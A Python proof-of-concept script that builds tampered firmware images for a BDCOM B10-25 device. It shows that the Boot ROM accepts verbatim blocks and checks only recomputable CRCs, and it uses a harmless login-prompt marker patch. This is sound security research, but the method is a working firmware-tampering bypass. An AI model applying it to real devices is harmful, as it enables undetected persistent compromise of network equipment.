#!/usr/bin/env python3
"""Build test images for the BDCOM BDCO-v3 container of B10-25 from the vendor file (read-only).

The vendor runtime image (SYS module) is stored as 510 proprietary-LZ blocks. The Boot ROM decoder
(0x8400D0D4) accepts an *uncompressed* block as well: when the block length equals the u16 output length
stored in its first two bytes plus two, the bytes are copied verbatim (0x8400D174 `bne` not taken).
So no compressor is needed to change any 32 KiB of the runtime image:

  1. patch the decompressed image (here: the CLI login prompt "Password: " -> "Pwn3d!!!: ", same length);
  2. replace the one compressed block that holds the patch by a verbatim block;
  3. write the new block length into the size table (0x30 + 2*idx), adjust the total length (0x10);
  4. optionally redo the only two integrity values the Boot ROM compares:
       block CRC  = low 16 bits of raw CRC-32 (poly 0xEDB88320, no final xor) of the block bytes
                    -> table at 0x1030 + 2*idx
       file CRC   = raw CRC-32 over header[0x2040] (bytes 0x24..0x27 zeroed) + all block bytes
                    -> header 0x24
No secret, key or vendor tool is involved anywhere.

Outputs (header + compressed stream, i.e. the bytes the Boot ROM loader reads):
  vendor_image.bin       untouched
  tampered_stale.bin     patched block, size fields fixed, both CRC values left stale
  tampered_blockcrc.bin  block CRC redone, file CRC left stale
  tampered_recrc.bin     both CRC values redone  <- what an attacker ships
  tampered_sys.bin       the patched decompressed image (reference for the emulated memory)
  manifest.json
"""
import hashlib
import json
import struct
import sys
import zlib
from pathlib import Path

PATCH_OFF = 0xD394B0                      # offset in the decompressed runtime image
OLD, NEW = b"Password: ", b"Pwn3d!!!: "   # same length (10 bytes); referenced by um_authen_cmd.c code (lui/addiu pairs, see verify_static.py)


def crc_raw(b):
    return zlib.crc32(b) ^ 0xFFFFFFFF      # the value the vendor crc32() (0x8402CE30) returns


def main():
    vendor, unpacked, outdir = (Path(a) for a in sys.argv[1:4])
    F = vendor.read_bytes()
    magic, typ, entry, load, clen, hsize = struct.unpack_from(">4s5I", F)
    assert (magic, typ, clen, hsize) == (b"BDCO", 3, 0x50A983, 0x2040)
    start, end = hsize, hsize + clen
    sizes = list(struct.unpack_from(">512H", F, 0x30))
    crcs = list(struct.unpack_from(">512H", F, 0x1030))
    offs, p = [], start
    for n in sizes:
        if not n:
            break
        offs.append(p)
        p += n
    nblk = len(offs)
    assert p == end and nblk == 510
    system = (unpacked / "system.bin").read_bytes()
    assert system[PATCH_OFF:PATCH_OFF + len(OLD)] == OLD, "patch site not found"
    idx, inner = PATCH_OFF >> 15, PATCH_OFF & 0x7FFF
    assert sum(0x8000 if i < nblk - 1 else 4320 for i in range(idx)) + inner == PATCH_OFF
    assert len(NEW) == len(OLD), "same-length patch only"
    tampered = system[:PATCH_OFF] + NEW + system[PATCH_OFF + len(NEW):]
    assert len(tampered) == len(system)
    assert sum(a != b for a, b in zip(system, tampered)) == sum(a != b for a, b in zip(OLD, NEW))   # only the patched bytes differ
    blk = tampered[idx * 0x8000:(idx + 1) * 0x8000]
    lit = struct.pack(">H", len(blk)) + blk                 # decoder: len == out_len + 2 -> verbatim copy
    assert len(lit) <= 0x8400                                # loader buffer: malloc(0x8400)
    base = bytearray(F[:offs[idx]] + lit + F[offs[idx] + sizes[idx]:end])
    new_clen = len(base) - hsize
    struct.pack_into(">I", base, 0x10, new_clen)
    struct.pack_into(">H", base, 0x30 + 2 * idx, len(lit))

    def finish(buf, fix_block, fix_file):
        buf = bytearray(buf)
        if fix_block:
            struct.pack_into(">H", buf, 0x1030 + 2 * idx, crc_raw(lit) & 0xFFFF)
        if fix_file:
            struct.pack_into(">I", buf, 0x24, crc_raw(bytes(buf[:0x24]) + bytes(4) + bytes(buf[0x28:])))
        return bytes(buf)

    outdir.mkdir(parents=True, exist_ok=True)
    images = {"vendor_image.bin": F[:end], "tampered_stale.bin": finish(base, 0, 0),
              "tampered_blockcrc.bin": finish(base, 1, 0), "tampered_recrc.bin": finish(base, 1, 1)}
    sys_sha = {"vendor_image.bin": hashlib.sha256(system).hexdigest()}
    for name in ("tampered_stale.bin", "tampered_blockcrc.bin", "tampered_recrc.bin"):
        sys_sha[name] = hashlib.sha256(tampered).hexdigest()
    manifest = {"patch": {"offset": PATCH_OFF, "block": idx, "offset_in_block": inner, "old": OLD.decode(),
                          "new": NEW.decode(), "va": "0x%08x" % (0x80008000 + PATCH_OFF)},
                "literal_block": {"index": idx, "old_compressed": sizes[idx], "new_compressed": len(lit),
                                  "old_crc16_entry": "%04x" % crcs[idx], "new_crc16_entry": "%04x" % (crc_raw(lit) & 0xFFFF)},
                "compressed_len": {"vendor": clen, "tampered": new_clen},
                "file_crc_0x24": {"vendor": "%08x" % struct.unpack_from(">I", F, 0x24)[0],
                                  "tampered_recrc": "%08x" % struct.unpack_from(">I", images["tampered_recrc.bin"], 0x24)[0]},
                "decompressed_len": len(system), "expect_memory_sha256": sys_sha, "images": {}}
    for name, blob in images.items():
        (outdir / name).write_bytes(blob)
        manifest["images"][name] = {"bytes": len(blob), "sha256": hashlib.sha256(blob).hexdigest()}
    (outdir / "tampered_sys.bin").write_bytes(tampered)
    (outdir / "manifest.json").write_text(json.dumps(manifest, indent=1) + "\n")
    print(f"vendor {vendor.name}: {len(F)} bytes, image = header(0x{hsize:x}) + {nblk} blocks = {end} bytes")
    print(f"patch @{PATCH_OFF:#x} (block {idx}+{inner:#x}, VA {manifest['patch']['va']}): {OLD!r} -> {NEW!r}")
    print(f"block {idx}: compressed {sizes[idx]} -> verbatim {len(lit)} bytes; CRC table entry "
          f"{crcs[idx]:04x} -> {crc_raw(lit) & 0xFFFF:04x}; stream {clen} -> {new_clen} bytes")
    for name, blob in images.items():
        m = manifest["images"][name]
        print(f"{name:24s} {m['bytes']:8d} bytes sha256={m['sha256']}  hdr+0x24={struct.unpack_from('>I', blob, 0x24)[0]:08x} "
              f"expect_memory_sha256={sys_sha[name]}")
    print("wrote", outdir)


if __name__ == "__main__":
    main()
